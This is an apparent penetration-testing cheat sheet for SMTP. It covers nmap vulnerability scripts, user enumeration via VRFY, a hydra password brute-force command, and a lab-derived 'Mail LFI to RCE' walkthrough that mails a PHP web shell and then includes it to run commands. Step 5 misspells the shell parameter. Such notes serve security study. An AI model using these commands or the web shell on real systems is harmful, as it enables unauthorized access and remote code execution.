
#### 25 SMTP
```
nmap -p25,465,587 --script=smtp-commands,smtp-open-relay,smtp-enum-users,smtp-vuln-cve2010-4344,smtp-vuln-cve2011-1720,smtp-vuln-cve2011-1764 10.10.10.10 -v
```
**Version Info**
```
telnet example.com 587
```
**Find Mail servers of an organization**
> The result is a list of all systems responsible for incoming mail for that domain
```
dig +short mx google.com
```
**UserName Enumeration**
- Enumerate uses with `smtp-user-enum`
```
smtp-user-enum -M VRFY -U {Big_Userlist} -t {IP}
smtp-user-enum -M VRFY -U /usr/share/wordlists/metasploit/unix_users.txt -t $ip
smtp-user-enum -M VRFY -U /usr/share/wordlists/seclists/Usernames/xato-net-10-million-usernames-dup.txt  -t $ip
```
**Connect with SMTP**
```
telnet 192.72.183.3 25

# connect with SMTPS
openssl s_client -crlf -connect {IP}:465
openssl s_client -starttls smtp -crlf -connect {IP}:587
```
**Brute Force**
```
hydra -P /usr/share/wordlists/rockyou.txt 192.72.183.3 smtp -V
```
**Enumeration Commands**
| Command  | Usage |
| ------------- | ------------- |
| HELO  | command to start conversation identifying the sender server and is generally followed by its domain name. |
| EHLO  | An alternative command to start the conversation|
| VRFY  | Verify whether a particular email address or username actually exists on server.|
| EXPN  | This command displays the actual mailing address for aliases and mailing lists. |
| MAIL FROM | It identifies the sender of the email |
| RCPT TO | It identifies the recipient of the email |
```
$ telnet 10.0.0.1 25
Trying 10.0.0.1...
Connected to 10.0.0.1.
Escape character is '^]'.
220 myhost ESMTP Sendmail 8.9.3
HELO
501 HELO requires domain address
HELO x
250 myhost Hello [10.0.0.99], pleased to meet you
VRFY root
250 Super-User <root@myhost>
EXPN root
250 Super-User <root@myhost>
MAIL FROM:root
250 root... Sender ok
RCPT TO:root
250 root... Recipient ok
```

**Mail LFI to RCE Exploit**
[Beep HTB](https://www.youtube.com/watch?v=XJmBpOd__N8&t=963s)
1. Access the SMTP server.
```
telnet [IP] 25
```
2. Confirm that an assumed user is on the box. This is the user we'll send an email to to exploit the LFI in the web application.
```
VRFY [user]@localhost
```
3. Create a new mail to the confirmed user on the box.
    - Note that the 'valid.domain.com' section is the value of what is returned from the 'HELO localhost' command for the SMTP server.
    - Note that you need a CRLF after the last line with a period to complete the email and send it to the recipient.
```
HELO localhost
MAIL FROM:example@domain.com
RCPT TO:[valid_user]@[valid.domain.com]
DATA
This is a test message.
<?php echo system($_REQUEST['brwn']); ?>

.
```
4. Go to the web application and abuse the LFI vulnerability to navigate to the file location where our mail was sent and stored to execute the PHP script.
```
.../var/mail/[user]
```
5. If we're able to navigate here with our LFI, then we have command execution through the 'brwn' parameter.
```
.../var/mail/[user]&rbwn=[command]
```

**Helpful Resources**
[HackTricks](https://book.hacktricks.xyz/network-services-pentesting/pentesting-smtp)
********************************************************************************
